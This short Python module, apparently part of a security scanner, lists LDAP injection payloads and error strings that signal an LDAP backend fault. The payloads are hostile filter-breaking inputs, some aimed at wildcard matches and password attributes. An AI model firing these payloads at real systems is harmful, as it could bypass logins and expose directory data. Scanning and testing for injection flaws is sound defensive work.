"""LDAP injection payloads and error signatures."""

PAYLOADS = [
    "*",
    "*)(uid=*))(|(uid=*",
    "*)(|(objectclass=*))",
    "*))%00",
    ")(cn=*",
    "admin*)((|userPassword=*)",
    "*)(mail=*)",
    "*()|%26'",
    "*)(|(password=*))",
]

# Substrings that indicate an LDAP backend error.
ERROR_SIGNATURES = [
    "javax.naming.directory",
    "javax.naming.namenotfoundexception",
    "ldapexception",
    "com.sun.jndi.ldap",
    "invalid dn syntax",
    "ldap_search",
    "ldap: error",
    "supplied argument is not a valid ldap",
    "protocol error",
    "sizelimit exceeded",
    "bad search filter",
    "unbalanced parenthesis",
]
